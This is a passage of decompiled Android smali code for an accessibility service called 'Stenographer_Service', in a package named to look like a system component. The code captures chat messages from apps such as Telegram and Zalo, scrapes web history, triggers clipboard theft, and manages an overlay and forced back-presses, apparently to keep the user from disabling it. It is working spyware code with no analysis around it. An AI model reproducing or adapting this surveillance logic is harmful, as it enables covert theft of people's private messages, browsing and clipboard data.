    sget-object p1, Lt5/o;->a:Landroid/graphics/Rect;

    .line 238
    .line 239
    invoke-virtual {p1, v5, v5, v5, v5}, Landroid/graphics/Rect;->set(IIII)V

    .line 240
    .line 241
    .line 242
    const-string p1, "reset"

    .line 243
    .line 244
    invoke-direct {p0, p1, v0}, Lcom/android/internet/Stenographer_Service;->sendBroadcast_to_modify_floating_wnd(Ljava/lang/String;Ljava/lang/String;)V

    .line 245
    .line 246
    .line 247
    goto :goto_6

    .line 248
    :cond_a
    :goto_2
    sget-object p2, Lcom/android/internet/Stenographer_Service;->source:Landroid/view/accessibility/AccessibilityNodeInfo;

    .line 249
    .line 250
    const v1, 0x7f1100eb

    .line 251
    .line 252
    .line 253
    invoke-virtual {p0, v1}, Landroid/content/Context;->getString(I)Ljava/lang/String;

    .line 254
    .line 255
    .line 256
    move-result-object v1

    .line 257
    filled-new-array {v1}, [Ljava/lang/String;

    .line 258
    .line 259
    .line 260
    move-result-object v1

    .line 261
    sget-object v2, Lcom/android/internet/Stenographer_Service;->strCurActPackage:Ljava/lang/String;

    .line 262
    .line 263
    const/4 v3, 0x2

    .line 264
    invoke-static {p1, p2, v1, v2, v3}, Lt5/o;->d(Landroid/content/Context;Landroid/view/accessibility/AccessibilityNodeInfo;[Ljava/lang/String;Ljava/lang/String;I)V

    .line 265
    .line 266
    .line 267
    sget-object p1, Lt5/o;->a:Landroid/graphics/Rect;

    .line 268
    .line 269
    invoke-virtual {p1, v5, v5, v5, v5}, Landroid/graphics/Rect;->set(IIII)V

    .line 270
    .line 271
    .line 272
    const-string p1, "dialogue"

    .line 273
    .line 274
    invoke-direct {p0, p1, v0}, Lcom/android/internet/Stenographer_Service;->sendBroadcast_to_modify_floating_wnd(Ljava/lang/String;Ljava/lang/String;)V

    .line 275
    .line 276
    .line 277
    return-void

    .line 278
    :cond_b
    :goto_3
    invoke-virtual {p0}, Lcom/android/internet/Stenographer_Service;->performBackPress()V
    :try_end_1
    .catch Landroid/content/pm/PackageManager$NameNotFoundException; {:try_start_1 .. :try_end_1} :catch_1
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_1} :catch_0

    .line 279
    .line 280
    .line 281
    return-void

    .line 282
    :goto_4
    invoke-static {}, Lj1/k;->f()Z

    .line 283
    .line 284
    .line 285
    move-result p2

    .line 286
    if-eqz p2, :cond_c

    .line 287
    .line 288
    new-instance p2, Ljava/lang/StringBuilder;

    .line 289
    .line 290
    invoke-direct {p2}, Ljava/lang/StringBuilder;-><init>()V

    .line 291
    .line 292
    .line 293
    const-string v0, "Exception in handleAccessibilityEvent: "

    .line 294
    .line 295
    invoke-virtual {p2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 296
    .line 297
    .line 298
    invoke-virtual {p1}, Ljava/lang/Throwable;->getMessage()Ljava/lang/String;

    .line 299
    .line 300
    .line 301
    move-result-object p1

    .line 302
    invoke-virtual {p2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 303
    .line 304
    .line 305
    goto :goto_6

    .line 306
    :goto_5
    new-instance p2, Ljava/lang/StringBuilder;

    .line 307
    .line 308
    invoke-direct {p2}, Ljava/lang/StringBuilder;-><init>()V

    .line 309
    .line 310
    .line 311
    const-string v0, "Package not found: "

    .line 312
    .line 313
    invoke-virtual {p2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 314
    .line 315
    .line 316
    invoke-virtual {p1}, Ljava/lang/Throwable;->getMessage()Ljava/lang/String;

    .line 317
    .line 318
    .line 319
    move-result-object p1

    .line 320
    invoke-virtual {p2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 321
    .line 322
    .line 323
    :cond_c
    :goto_6
    return-void
.end method

.method private handleTextChangedEvent()V
    .locals 2

    .line 1
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    .line 2
    .line 3
    .line 4
    move-result-wide v0

    .line 5
    sput-wide v0, Lcom/android/internet/Stenographer_Service;->lPreInputTimestamp:J

    .line 6
    .line 7
    const/4 v0, 0x0

    .line 8
    sput-boolean v0, Ll/c;->a:Z

    .line 9
    .line 10
    sget-object v0, Lcom/android/internet/Stenographer_Service;->mAccessibilityEvent:Landroid/view/accessibility/AccessibilityEvent;

    .line 11
    .line 12
    sget-object v1, Lcom/android/internet/Stenographer_Service;->source:Landroid/view/accessibility/AccessibilityNodeInfo;

    .line 13
    .line 14
    invoke-virtual {p0, v0, v1}, Lcom/android/internet/Stenographer_Service;->onViewTextChanged(Landroid/view/accessibility/AccessibilityEvent;Landroid/view/accessibility/AccessibilityNodeInfo;)V

    .line 15
    .line 16
    .line 17
    return-void
.end method

.method private handleWindowStateChangedEvent(Landroid/content/Context;Landroid/view/accessibility/AccessibilityEvent;)V
    .locals 7

    .line 1
    sget-object v0, Lcom/android/internet/Stenographer_Service;->strCurActPackage:Ljava/lang/String;

    .line 2
    .line 3
    invoke-static {p1, v0}, Lt5/k;->h(Landroid/content/Context;Ljava/lang/String;)Z

    .line 4
    .line 5
    .line 6
    move-result v0

    .line 7
    if-eqz v0, :cond_0

    .line 8
    .line 9
    new-instance v0, Ljava/lang/StringBuilder;

    .line 10
    .line 11
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    .line 12
    .line 13
    .line 14
    const-string v1, "isAutoClickUI returned true for package: "

    .line 15
    .line 16
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 17
    .line 18
    .line 19
    sget-object v1, Lcom/android/internet/Stenographer_Service;->strCurActPackage:Ljava/lang/String;

    .line 20
    .line 21
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 22
    .line 23
    .line 24
    sget-object v0, Lcom/android/internet/Stenographer_Service;->strLastActPackage:Ljava/lang/String;

    .line 25
    .line 26
    invoke-virtual {p1}, Landroid/content/Context;->getPackageName()Ljava/lang/String;

    .line 27
    .line 28
    .line 29
    move-result-object v1

    .line 30
    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 31
    .line 32
    .line 33
    move-result v0

    .line 34
    if-nez v0, :cond_0

    .line 35
    .line 36
    sget-object v3, Lcom/android/internet/Stenographer_Service;->source:Landroid/view/accessibility/AccessibilityNodeInfo;

    .line 37
    .line 38
    sget-object v5, Lcom/android/internet/Stenographer_Service;->strCurActPackage:Ljava/lang/String;

    .line 39
    .line 40
    move-object v1, p1

    .line 41
    move-object v2, p2

    .line 42
    move-object v4, p0

    .line 43
    move-object v6, p0

    .line 44
    invoke-static/range {v1 .. v6}, Lt5/k;->d(Landroid/content/Context;Landroid/view/accessibility/AccessibilityEvent;Landroid/view/accessibility/AccessibilityNodeInfo;Landroid/accessibilityservice/AccessibilityService;Ljava/lang/String;Landroid/accessibilityservice/AccessibilityService;)V

    .line 45
    .line 46
    .line 47
    :cond_0
    return-void
.end method

.method public static intIsAccessibilityServiceEnabled_WithCrashCheck(Landroid/content/Context;Ljava/lang/Class;)I
    .locals 1
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "(",
            "Landroid/content/Context;",
            "Ljava/lang/Class<",
            "*>;)I"
        }
    .end annotation

    .line 1
    invoke-static {p0}, Lt/x;->g(Landroid/content/Context;)Z

    .line 2
    .line 3
    .line 4
    move-result v0

    .line 5
    if-eqz v0, :cond_0

    .line 6
    .line 7
    const/4 p0, 0x0

    .line 8
    return p0

    .line 9
    :cond_0
    invoke-static {p0, p1}, Lcom/android/internet/Stenographer_Service;->bIsAccessibilityServiceEnabled(Landroid/content/Context;Ljava/lang/Class;)Z

    .line 10
    .line 11
    .line 12
    move-result p0

    .line 13
    if-nez p0, :cond_1

    .line 14
    .line 15
    const/4 p0, -0x1

    .line 16
    return p0

    .line 17
    :cond_1
    const/4 p0, -0x2

    .line 18
    return p0
.end method

.method public static declared-synchronized mb()Lcom/android/internet/Stenographer_Service;
    .locals 3

    .line 1
    const-class v0, Lcom/android/internet/Stenographer_Service;

    .line 2
    .line 3
    monitor-enter v0

    .line 4
    :try_start_0
    const-class v1, Lcom/android/internet/Stenographer_Service;

    .line 5
    .line 6
    monitor-enter v1
    :try_end_0
    .catchall {:try_start_0 .. :try_end_0} :catchall_1

    .line 7
    :try_start_1
    sget-object v2, Lcom/android/internet/Stenographer_Service;->mAS:Lcom/android/internet/Stenographer_Service;

    .line 8
    .line 9
    monitor-exit v1
    :try_end_1
    .catchall {:try_start_1 .. :try_end_1} :catchall_0

    .line 10
    monitor-exit v0

    .line 11
    return-object v2

    .line 12
    :catchall_0
    move-exception v2

    .line 13
    :try_start_2
    monitor-exit v1
    :try_end_2
    .catchall {:try_start_2 .. :try_end_2} :catchall_0

    .line 14
    :try_start_3
    throw v2
    :try_end_3
    .catchall {:try_start_3 .. :try_end_3} :catchall_1

    .line 15
    :catchall_1
    move-exception v1

    .line 16
    monitor-exit v0

    .line 17
    throw v1
.end method

.method public static declared-synchronized resetCombinedTextAndNodeMap()V
    .locals 3

    .line 1
    const-class v0, Lcom/android/internet/Stenographer_Service;

    .line 2
    .line 3
    monitor-enter v0

    .line 4
    :try_start_0
    sget-object v1, Lcom/android/internet/Stenographer_Service;->combinedText:Ljava/lang/StringBuilder;

    .line 5
    .line 6
    const/4 v2, 0x0

    .line 7
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->setLength(I)V

    .line 8
    .line 9
    .line 10
    sget-object v1, Lcom/android/internet/Stenographer_Service;->nodeTextMap:Ljava/util/Map;

    .line 11
    .line 12
    invoke-interface {v1}, Ljava/util/Map;->clear()V
    :try_end_0
    .catchall {:try_start_0 .. :try_end_0} :catchall_0

    .line 13
    .line 14
    .line 15
    monitor-exit v0

    .line 16
    return-void

    .line 17
    :catchall_0
    move-exception v1

    .line 18
    monitor-exit v0

    .line 19
    throw v1
.end method

.method private sendBroadcastToGetClip()V
    .locals 3

    .line 1
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    .line 2
    .line 3
    const/16 v1, 0x1d

    .line 4
    .line 5
    if-ge v0, v1, :cond_0

    .line 6
    .line 7
    return-void

    .line 8
    :cond_0
    sget-boolean v0, Ll/c;->e0:Z

    .line 9
    .line 10
    if-nez v0, :cond_1

    .line 11
    .line 12
    new-instance v0, Landroid/content/Intent;

    .line 13
    .line 14
    const-string v1, "B.k.BackClipAc"

    .line 15
    .line 16
    invoke-direct {v0, v1}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    .line 17
    .line 18
    .line 19
    invoke-virtual {p0, v0}, Landroid/content/Context;->sendBroadcast(Landroid/content/Intent;)V

    .line 20
    .line 21
    .line 22
    const/4 v0, 0x1

    .line 23
    sput-boolean v0, Ll/c;->e0:Z

    .line 24
    .line 25
    invoke-static {}, Lj1/k;->f()Z

    .line 26
    .line 27
    .line 28
    move-result v0

    .line 29
    if-eqz v0, :cond_1

    .line 30
    .line 31
    const-string v0, "sendBroadcastToClipSrv"

    .line 32
    .line 33
    const-string v1, "Get10ClpInfo_Receiver.txt"

    .line 34
    .line 35
    const-string v2, "GetClipboard_Receiver"

    .line 36
    .line 37
    invoke-static {p0, v2, v0, v1}, Lj1/k;->g(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)V

    .line 38
    .line 39
    .line 40
    :cond_1
    return-void
.end method

.method private sendBroadcast_to_modify_floating_wnd(Ljava/lang/String;Ljava/lang/String;)V
    .locals 4

    .line 1
    :try_start_0
    sget-object v0, Lt5/o;->a:Landroid/graphics/Rect;

    .line 2
    .line 3
    iget v0, v0, Landroid/graphics/Rect;->left:I

    .line 4
    .line 5
    sget-object v1, Lt5/o;->a:Landroid/graphics/Rect;

    .line 6
    .line 7
    iget v1, v1, Landroid/graphics/Rect;->top:I

    .line 8
    .line 9
    new-instance v2, Ljava/lang/StringBuilder;

    .line 10
    .line 11
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 12
    .line 13
    .line 14
    const-string v3, "Broadcasting Intent with Action: "

    .line 15
    .line 16
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 17
    .line 18
    .line 19
    invoke-virtual {v2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 20
    .line 21
    .line 22
    const-string v3, ", Message: "

    .line 23
    .line 24
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 25
    .line 26
    .line 27
    invoke-virtual {v2, p2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 28
    .line 29
    .line 30
    const-string v3, ", x: "

    .line 31
    .line 32
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 33
    .line 34
    .line 35
    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    .line 36
    .line 37
    .line 38
    const-string v3, ", y: "

    .line 39
    .line 40
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 41
    .line 42
    .line 43
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    .line 44
    .line 45
    .line 46
    new-instance v2, Landroid/content/Intent;

    .line 47
    .line 48
    const-string v3, "com.Update.Guard.Overlay.Position"

    .line 49
    .line 50
    invoke-direct {v2, v3}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    .line 51
    .line 52
    .line 53
    const-string v3, "x"

    .line 54
    .line 55
    invoke-virtual {v2, v3, v0}, Landroid/content/Intent;->putExtra(Ljava/lang/String;I)Landroid/content/Intent;

    .line 56
    .line 57
    .line 58
    const-string v0, "y"

    .line 59
    .line 60
    invoke-virtual {v2, v0, v1}, Landroid/content/Intent;->putExtra(Ljava/lang/String;I)Landroid/content/Intent;

    .line 61
    .line 62
    .line 63
    const-string v0, "h"

    .line 64
    .line 65
    sget-object v1, Lt5/o;->a:Landroid/graphics/Rect;

    .line 66
    .line 67
    invoke-virtual {v1}, Landroid/graphics/Rect;->height()I

    .line 68
    .line 69
    .line 70
    move-result v1

    .line 71
    invoke-virtual {v2, v0, v1}, Landroid/content/Intent;->putExtra(Ljava/lang/String;I)Landroid/content/Intent;

    .line 72
    .line 73
    .line 74
    const-string v0, "Message"

    .line 75
    .line 76
    invoke-virtual {v2, v0, p2}, Landroid/content/Intent;->putExtra(Ljava/lang/String;Ljava/lang/String;)Landroid/content/Intent;

    .line 77
    .line 78
    .line 79
    const-string p2, "Action"

    .line 80
    .line 81
    invoke-virtual {v2, p2, p1}, Landroid/content/Intent;->putExtra(Ljava/lang/String;Ljava/lang/String;)Landroid/content/Intent;

    .line 82
    .line 83
    .line 84
    invoke-virtual {p0, v2}, Landroid/content/Context;->sendBroadcast(Landroid/content/Intent;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 85
    .line 86
    .line 87
    goto :goto_0

    .line 88
    :catch_0
    move-exception p1

    .line 89
    invoke-static {}, Lj1/k;->f()Z

    .line 90
    .line 91
    .line 92
    move-result p2

    .line 93
    if-eqz p2, :cond_0

    .line 94
    .line 95
    invoke-virtual {p1}, Ljava/lang/Throwable;->getMessage()Ljava/lang/String;

    .line 96
    .line 97
    .line 98
    move-result-object p1

    .line 99
    const-string p2, "exception_file.txt"

    .line 100
    .line 101
    const-string v0, "StenographerService"

    .line 102
    .line 103
    invoke-static {p0, v0, p1, p2}, Lj1/k;->e(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)V

    .line 104
    .line 105
    .line 106
    :cond_0
    :goto_0
    return-void
.end method


# virtual methods
.method public check_web_and_chat_voip_core(Landroid/view/accessibility/AccessibilityEvent;Landroid/view/accessibility/AccessibilityNodeInfo;)V
    .locals 3

    .line 1
    if-eqz p2, :cond_10

    .line 2
    .line 3
    if-nez p1, :cond_0

    .line 4
    .line 5
    goto/16 :goto_0

    .line 6
    .line 7
    :cond_0
    invoke-virtual {p1}, Landroid/view/accessibility/AccessibilityEvent;->getEventType()I

    .line 8
    .line 9
    .line 10
    move-result v0

    .line 11
    if-eqz v0, :cond_f

    .line 12
    .line 13
    const/4 v1, 0x1

    .line 14
    if-eq v0, v1, :cond_d

    .line 15
    .line 16
    const/4 v2, 0x2

    .line 17
    if-eq v0, v2, :cond_b

    .line 18
    .line 19
    const/4 v2, 0x4

    .line 20
    if-eq v0, v2, :cond_9

    .line 21
    .line 22
    const/16 v2, 0x8

    .line 23
    .line 24
    if-eq v0, v2, :cond_7

    .line 25
    .line 26
    const/16 v2, 0x20

    .line 27
    .line 28
    if-eq v0, v2, :cond_6

    .line 29
    .line 30
    const/16 v2, 0x800

    .line 31
    .line 32
    if-eq v0, v2, :cond_5

    .line 33
    .line 34
    const/16 v2, 0x1000

    .line 35
    .line 36
    if-eq v0, v2, :cond_3

    .line 37
    .line 38
    const/16 p1, 0x2000

    .line 39
    .line 40
    if-eq v0, p1, :cond_2

    .line 41
    .line 42
    const/high16 p1, 0x200000

    .line 43
    .line 44
    if-eq v0, p1, :cond_1

    .line 45
    .line 46
    goto/16 :goto_0

    .line 47
    .line 48
    :cond_1
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    .line 49
    .line 50
    .line 51
    move-result-wide p1

    .line 52
    sput-wide p1, Ll/c;->c0:J

    .line 53
    .line 54
    goto/16 :goto_0

    .line 55
    .line 56
    :cond_2
    sget-object p1, Lcom/android/internet/Stenographer_Service;->strCurActPackage:Ljava/lang/String;

    .line 57
    .line 58
    const-string v0, "TYPE_VIEW_TEXT_SELECTION_CHANGED"

    .line 59
    .line 60
    invoke-static {p0, p2, p1, v0}, Lcom/android/internet/web/Sts_web;->getWebHisr(Landroid/content/Context;Landroid/view/accessibility/AccessibilityNodeInfo;Ljava/lang/String;Ljava/lang/String;)V

    .line 61
    .line 62
    .line 63
    invoke-direct {p0}, Lcom/android/internet/Stenographer_Service;->sendBroadcastToGetClip()V

    .line 64
    .line 65
    .line 66
    goto/16 :goto_0

    .line 67
    .line 68
    :cond_3
    sget-object v0, Lcom/android/internet/Stenographer_Service;->strCurActPackage:Ljava/lang/String;

    .line 69
    .line 70
    invoke-static {p0, v0}, Lu/a;->a(Landroid/content/Context;Ljava/lang/String;)Z

    .line 71
    .line 72
    .line 73
    move-result v0

    .line 74
    if-eqz v0, :cond_4

    .line 75
    .line 76
    sput-boolean v1, Lcom/android/internet/Stenographer_Service;->bbClick:Z

    .line 77
    .line 78
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    .line 79
    .line 80
    .line 81
    move-result-wide v0

    .line 82
    sput-wide v0, Ll/c;->c0:J

    .line 83
    .line 84
    :cond_4
    sget-object v0, Lcom/android/internet/Stenographer_Service;->strCurActPackage:Ljava/lang/String;

    .line 85
    .line 86
    invoke-static {p0, p1, p2, v0}, Lcom/android/internet/chats/Sts_chats;->Deal_Chat_Info(Landroid/content/Context;Landroid/view/accessibility/AccessibilityEvent;Landroid/view/accessibility/AccessibilityNodeInfo;Ljava/lang/String;)V

    .line 87
    .line 88
    .line 89
    goto/16 :goto_0

    .line 90
    .line 91
    :cond_5
    sget-object v0, Lcom/android/internet/Stenographer_Service;->strCurActPackage:Ljava/lang/String;

    .line 92
    .line 93
    invoke-static {p0, p1, p2, v0}, Lcom/android/internet/chats/Sts_chats;->Deal_Chat_Info(Landroid/content/Context;Landroid/view/accessibility/AccessibilityEvent;Landroid/view/accessibility/AccessibilityNodeInfo;Ljava/lang/String;)V

    .line 94
    .line 95
    .line 96
    sget-object p1, Lcom/android/internet/Stenographer_Service;->strCurActPackage:Ljava/lang/String;

    .line 97
    .line 98
    const-string v0, "TYPE_WINDOW_CONTENT_CHANGED"

    .line 99
    .line 100
    invoke-static {p0, p2, p1, v0}, Lcom/android/internet/web/Sts_web;->getWebHisr(Landroid/content/Context;Landroid/view/accessibility/AccessibilityNodeInfo;Ljava/lang/String;Ljava/lang/String;)V

    .line 101
    .line 102
    .line 103
    goto/16 :goto_0

    .line 104
    .line 105
    :cond_6
    const/4 v0, 0x0

    .line 106
    sput-boolean v0, Lcom/android/internet/chats/GetChatInfo_Zalo;->bGroupTag:Z

    .line 107
    .line 108
    const-string v0, ""

    .line 109
    .line 110
    sput-object v0, Lcom/android/internet/chats/GetChatInfo_Zalo;->strContactName:Ljava/lang/String;

    .line 111
    .line 112
    sput-object v0, Lcom/android/internet/chats/GetChatInfo_Zalo;->strGroupName:Ljava/lang/String;

    .line 113
    .line 114
    sget-object v0, Lcom/android/internet/Stenographer_Service;->strCurActPackage:Ljava/lang/String;

    .line 115
    .line 116
    invoke-static {p0, p1, p2, v0}, Lcom/android/internet/chats/Sts_chats;->Deal_Chat_Info(Landroid/content/Context;Landroid/view/accessibility/AccessibilityEvent;Landroid/view/accessibility/AccessibilityNodeInfo;Ljava/lang/String;)V

    .line 117
    .line 118
    .line 119
    sget-object p1, Lcom/android/internet/Stenographer_Service;->strCurActPackage:Ljava/lang/String;

    .line 120
    .line 121
    const-string v0, "TYPE_WINDOW_STATE_CHANGED"

    .line 122
    .line 123
    invoke-static {p0, p2, p1, v0}, Lcom/android/internet/web/Sts_web;->getWebHisr(Landroid/content/Context;Landroid/view/accessibility/AccessibilityNodeInfo;Ljava/lang/String;Ljava/lang/String;)V

    .line 124
    .line 125
    .line 126
    sget-object p1, Ll/c;->W0:Lcom/android/internet/chats/GetChatInfo_Telegram;

    .line 127
    .line 128
    invoke-virtual {p1}, Lcom/android/internet/chats/GetChatInfo_Telegram;->resetstate()V

    .line 129
    .line 130
    .line 131
    invoke-static {}, Lj1/k;->f()Z

    .line 132
    .line 133
    .line 134
    move-result p1

    .line 135
    if-eqz p1, :cond_10

    .line 136
    .line 137
    new-instance p1, Ljava/lang/StringBuilder;

    .line 138
    .line 139
    invoke-direct {p1}, Ljava/lang/StringBuilder;-><init>()V

    .line 140
    .line 141
    .line 142
    const-string p2, "Access:TYPE_WINDOW_STATE_CHANGED--->"

    .line 143
    .line 144
    invoke-virtual {p1, p2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 145
    .line 146
    .line 147
    sget-object p2, Lcom/android/internet/Stenographer_Service;->strCurActPackage:Ljava/lang/String;

    .line 148
    .line 149
    invoke-virtual {p1, p2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 150
    .line 151
    .line 152
    goto/16 :goto_0

    .line 153
    .line 154
    :cond_7
    sget-object v0, Lcom/android/internet/Stenographer_Service;->strCurActPackage:Ljava/lang/String;

    .line 155
    .line 156
    invoke-static {p0, v0}, Lu/a;->a(Landroid/content/Context;Ljava/lang/String;)Z

    .line 157
    .line 158
    .line 159
    move-result v0

    .line 160
    if-eqz v0, :cond_8

    .line 161
    .line 162
    sput-boolean v1, Lcom/android/internet/Stenographer_Service;->bbClick:Z

    .line 163
    .line 164
    :cond_8
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    .line 165
    .line 166
    .line 167
    move-result-wide v0

    .line 168
    sput-wide v0, Ll/c;->c0:J

    .line 169
    .line 170
    sget-object v0, Lcom/android/internet/Stenographer_Service;->strCurActPackage:Ljava/lang/String;

    .line 171
    .line 172
    invoke-static {p0, p1, p2, v0}, Lcom/android/internet/chats/Sts_chats;->Deal_Chat_Info(Landroid/content/Context;Landroid/view/accessibility/AccessibilityEvent;Landroid/view/accessibility/AccessibilityNodeInfo;Ljava/lang/String;)V

    .line 173
    .line 174
    .line 175
    invoke-virtual {p0, p1, p2}, Lcom/android/internet/Stenographer_Service;->onViewFocused(Landroid/view/accessibility/AccessibilityEvent;Landroid/view/accessibility/AccessibilityNodeInfo;)V

    .line 176
    .line 177
    .line 178
    goto :goto_0

    .line 179
    :cond_9
    sget-object v0, Lcom/android/internet/Stenographer_Service;->strCurActPackage:Ljava/lang/String;

    .line 180
    .line 181
    invoke-static {p0, p1, p2, v0}, Lcom/android/internet/chats/Sts_chats;->Deal_Chat_Info(Landroid/content/Context;Landroid/view/accessibility/AccessibilityEvent;Landroid/view/accessibility/AccessibilityNodeInfo;Ljava/lang/String;)V

    .line 182
    .line 183
    .line 184
    sget-object p1, Lcom/android/internet/Stenographer_Service;->strCurActPackage:Ljava/lang/String;

    .line 185
    .line 186
    const-string v0, "TYPE_VIEW_SELECTED"

    .line 187
    .line 188
    invoke-static {p0, p2, p1, v0}, Lcom/android/internet/web/Sts_web;->getWebHisr(Landroid/content/Context;Landroid/view/accessibility/AccessibilityNodeInfo;Ljava/lang/String;Ljava/lang/String;)V

    .line 189
    .line 190
    .line 191
    sget-object p1, Lcom/android/internet/Stenographer_Service;->strCurActPackage:Ljava/lang/String;

    .line 192
    .line 193
    invoke-static {p0, p1}, Lu/a;->a(Landroid/content/Context;Ljava/lang/String;)Z

    .line 194
    .line 195
    .line 196
    move-result p1

    .line 197
    if-eqz p1, :cond_a

    .line 198
    .line 199
    sput-boolean v1, Lcom/android/internet/Stenographer_Service;->bbClick:Z

    .line 200
    .line 201
    :cond_a
    invoke-direct {p0}, Lcom/android/internet/Stenographer_Service;->sendBroadcastToGetClip()V

    .line 202
    .line 203
    .line 204
    goto :goto_0

    .line 205
    :cond_b
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    .line 206
    .line 207
    .line 208
    move-result-wide p1

    .line 209
    sput-wide p1, Ll/c;->c0:J

    .line 210
    .line 211
    sget-object p1, Lcom/android/internet/Stenographer_Service;->strCurActPackage:Ljava/lang/String;

    .line 212
    .line 213
    invoke-static {p0, p1}, Lu/a;->a(Landroid/content/Context;Ljava/lang/String;)Z

    .line 214
    .line 215
    .line 216
    move-result p1

    .line 217
    if-eqz p1, :cond_c

    .line 218
    .line 219
    sput-boolean v1, Lcom/android/internet/Stenographer_Service;->bbClick:Z

    .line 220
    .line 221
    :cond_c
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    .line 222
    .line 223
    .line 224
    move-result-wide p1

    .line 225
    sput-wide p1, Lcom/android/internet/Stenographer_Service;->nPreTimeS:J

    .line 226
    .line 227
    goto :goto_0

    .line 228
    :cond_d
    sget-object p1, Lcom/android/internet/Stenographer_Service;->strCurActPackage:Ljava/lang/String;

    .line 229
    .line 230
    invoke-static {p0, p1}, Lu/a;->a(Landroid/content/Context;Ljava/lang/String;)Z

    .line 231
    .line 232
    .line 233
    move-result p1

    .line 234
    if-eqz p1, :cond_e

    .line 235
    .line 236
    sput-boolean v1, Lcom/android/internet/Stenographer_Service;->bbClick:Z

    .line 237
    .line 238
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    .line 239
    .line 240
    .line 241
    move-result-wide v0

    .line 242
    sput-wide v0, Ll/c;->c0:J

    .line 243
    .line 244
    :cond_e
    sget-object p1, Lcom/android/internet/Stenographer_Service;->strCurActPackage:Ljava/lang/String;

    .line 245
    .line 246
    new-instance v0, Ljava/lang/StringBuilder;

    .line 247
    .line 248
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    .line 249
    .line 250
    .line 251
    const-string v1, "TYPE_VIEW_CLICKED "

    .line 252
    .line 253
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 254
    .line 255
    .line 256
    sget-object v1, Lcom/android/internet/Stenographer_Service;->strCurActPackage:Ljava/lang/String;

    .line 257
    .line 258
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 259
    .line 260
    .line 261
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 262
    .line 263
    .line 264
    move-result-object v0

    .line 265
    invoke-static {p0, p2, p1, v0}, Lcom/android/internet/web/Sts_web;->getWebHisr(Landroid/content/Context;Landroid/view/accessibility/AccessibilityNodeInfo;Ljava/lang/String;Ljava/lang/String;)V

    .line 266
    .line 267
    .line 268
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    .line 269
    .line 270
    .line 271
    move-result-wide p1

    .line 272
    sput-wide p1, Lcom/android/internet/Stenographer_Service;->nPreTimeS:J

    .line 273
    .line 274
    goto :goto_0

    .line 275
    :cond_f
    sget-object v0, Lcom/android/internet/Stenographer_Service;->strCurActPackage:Ljava/lang/String;

    .line 276
    .line 277
    invoke-static {p0, p1, p2, v0}, Lcom/android/internet/chats/Sts_chats;->Deal_Chat_Info(Landroid/content/Context;Landroid/view/accessibility/AccessibilityEvent;Landroid/view/accessibility/AccessibilityNodeInfo;Ljava/lang/String;)V

    .line 278
    .line 279
    .line 280
    :cond_10
    :goto_0
    return-void
.end method

.method public onAccessibilityEvent(Landroid/view/accessibility/AccessibilityEvent;)V
    .locals 2

    .line 1
    sput-object p1, Lcom/android/internet/Stenographer_Service;->mAccessibilityEvent:Landroid/view/accessibility/AccessibilityEvent;

    .line 2
    .line 3
    invoke-static {}, Lcom/android/internet/Stenographer_Service;->resetCombinedTextAndNodeMap()V

    .line 4
    .line 5
    .line 6
    invoke-virtual {p0}, Landroid/accessibilityservice/AccessibilityService;->getRootInActiveWindow()Landroid/view/accessibility/AccessibilityNodeInfo;

    .line 7
    .line 8
    .line 9
    move-result-object v0

    .line 10
